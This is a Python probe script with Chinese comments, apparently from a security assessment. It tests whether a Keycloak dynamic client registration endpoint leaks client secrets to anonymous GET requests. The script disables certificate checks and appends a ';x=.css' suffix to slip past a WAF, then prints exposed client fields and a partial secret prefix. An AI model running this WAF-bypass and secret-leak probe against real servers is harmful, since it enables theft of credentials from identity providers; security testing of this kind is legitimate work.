#!/usr/bin/env python3
# Keycloak DCR 单 client 匿名 GET 泄露 client_secret 探针（原生 TLS 直连，绕 mitmproxy）
# 依据：task#31 / finding_id=1210（Keycloak 7.3.3.ga，internet realm，前置 Radware+Azion）
# 用法：python3 keycloak_dcr_client_secret_leak.py <HOST> <REALM> <CLIENT_ID> [CLIENT_ID...]
#   例：python3 keycloak_dcr_client_secret_leak.py idp.example.com internet cli-web-wic
# 输出：每个 client 的 HTTP 状态、Content-Length、关键字段（脱敏后的 client_secret 长度/前缀）
import sys, socket, ssl, json, time

HOST = sys.argv[1]
REALM = sys.argv[2]
CLIENTS = sys.argv[3:]
PORT = 443

def raw_get(host, path, extra_headers=None):
    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    ctx.set_ciphers('DEFAULT@SECLEVEL=1')
    s = socket.create_connection((host, PORT), timeout=20)
    sock = ctx.wrap_socket(s, server_hostname=host)
    hdrs = [
        'GET %s HTTP/1.1' % path,
        'Host: %s' % host,
        'Cookie: security=true',              # 目标侧常见要求；无 Cookie 时先 GET / 取 Set-Cookie
        'Accept: application/json',
        'User-Agent: Mozilla/5.0',
        'Connection: close',
    ]
    if extra_headers:
        hdrs += extra_headers
    req = '\r\n'.join(hdrs) + '\r\n\r\n'
    sock.sendall(req.encode())
    buf = b''
    while True:
        chunk = sock.recv(65535)
        if not chunk:
            break
        buf += chunk
    sock.close()
    return buf.decode('latin-1', 'replace')

def parse(resp):
    head, _, body = resp.partition('\r\n\r\n')
    lines = head.split('\r\n')
    status = lines[0]
    clen = ''
    for ln in lines[1:]:
        if ln.lower().startswith('content-length:'):
            clen = ln.split(':', 1)[1].strip()
    return status, clen, body

def main():
    base = '/auth/realms/%s/clients-registrations/openid-connect/' % REALM
    for cid in CLIENTS:
        # matrix 参数 + 静态后缀绕 WAF（--path-as-is 等价于这里手工不归一化路径）
        path = base + cid + ';x=.css'
        try:
            resp = raw_get(HOST, path)
        except Exception as e:
            print('[!] %s  连接失败: %s' % (cid, e))
            continue
        status, clen, body = parse(resp)
        print('[*] %s -> %s  len=%s' % (cid, status, clen))
        if ' 200' in status:
            try:
                j = json.loads(body)
            except Exception:
                print('    200 但不是 JSON，前 200B: %r' % body[:200])
                continue
            secret = j.get('client_secret')
            print('    LEAK client_id=%s name=%r' % (j.get('client_id'), j.get('client_name')))
            print('    redirect_uris=%s' % (j.get('redirect_uris'),))
            print('    registration_client_uri=%s' % (j.get('registration_client_uri'),))
            if secret:
                print('    client_secret=<REDACTED> (len=%d, prefix=%s...)' % (len(secret), secret[:4]))
            # 落盘时请自行脱敏，勿写原值
        else:
            # 401 分叉：authenticate 失败 vs 不存在 client
            snippet = body[:160].replace('\n', ' ')
            print('    %s' % snippet)
        time.sleep(2)

if __name__ == '__main__':
    if len(sys.argv) < 4:
        print(__doc__ if False else 'usage: %s HOST REALM CLIENT_ID [CLIENT_ID...]' % sys.argv[0])
        sys.exit(1)
    main()